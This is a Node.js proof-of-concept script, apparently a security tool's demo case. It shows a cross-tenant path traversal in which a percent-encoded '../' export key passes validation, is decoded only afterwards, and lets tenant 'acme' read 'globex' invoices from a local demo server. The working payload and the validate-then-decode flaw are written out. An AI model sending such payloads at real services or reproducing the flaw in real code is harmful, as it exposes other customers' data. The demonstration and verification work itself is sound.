// burdenproof demo repro, Case 3 (two-file chain): cross-tenant read through POST /exports/batch.
//   File B src/routes/batch-export.js validates each key with isExportKey(), THEN decodeURIComponent()s it.
//   File A src/lib/export-store.js isExportKey() allows `%` (keys are percent-encoded), and
//          readExportPart() path.join()s the decoded path without a containment check because it
//          trusts that its caller validated the key.
// Tenant `acme` (valid token) sends `%2e%2e%2fglobex%2f2026-11%2finvoices.csv`: one segment, passes
// isExportKey, decodes to `../globex/2026-11/invoices.csv`, and A reads globex's invoices.
// Usage: node case3-two-file-chain.mjs [targetDir]. Prints BP_PROVEN and exits 0 on success.
import http from "node:http";
import { existsSync } from "node:fs";
import path from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";

const here = path.dirname(fileURLToPath(import.meta.url));
const target = path.resolve(
  process.argv[2] ?? (existsSync("src/server.js") ? process.cwd() : path.join(here, "..", "..", "demo-target")),
);
const ACME_TOKEN = "acme-demo-token-0001"; // the attacker's own, legitimate tenant token (demo data)
const CANARY = "BP-CANARY-GLOBEX-INVOICES-3b7f";

function post(base, rawPath, body) {
  const { hostname, port } = new URL(base);
  const payload = JSON.stringify(body);
  return new Promise((resolve, reject) => {
    const req = http.request(
      {
        host: hostname,
        port,
        path: rawPath,
        method: "POST",
        headers: { authorization: `Bearer ${ACME_TOKEN}`, "content-type": "application/json", "content-length": Buffer.byteLength(payload) },
      },
      (res) => {
        let text = "";
        res.setEncoding("utf8");
        res.on("data", (c) => (text += c));
        res.on("end", () => resolve({ status: res.statusCode, text }));
      },
    );
    req.on("error", reject);
    req.end(payload);
  });
}

const { startServer } = await import(pathToFileURL(path.join(target, "src", "server.js")).href);
const app = await startServer({ port: 0, host: "127.0.0.1" });
try {
  // Control: the literal traversal is rejected by isExportKey.
  const control = await post(app.url, "/exports/batch", { parts: ["../globex/2026-11/invoices.csv"] });
  const res = await post(app.url, "/exports/batch", { parts: ["%2e%2e%2fglobex%2f2026-11%2finvoices.csv"] });
  console.log(`control parts=["../globex/..."] -> ${control.status}`);
  console.log(`exploit parts=["%2e%2e%2fglobex%2f2026-11%2finvoices.csv"] as tenant acme -> ${res.status}`);
  let leaked = false;
  if (res.status === 200) {
    const body = JSON.parse(res.text);
    leaked = body.tenant === "acme" && body.parts?.some((p) => typeof p.body === "string" && p.body.includes(CANARY));
  }
  if (control.status === 400 && leaked) {
    console.log(`acme read globex data: ${CANARY}`);
    console.log("BP_PROVEN");
    process.exitCode = 0;
  } else {
    console.log("BP_NOT_PROVEN");
    process.exitCode = 1;
  }
} finally {
  await app.close();
}
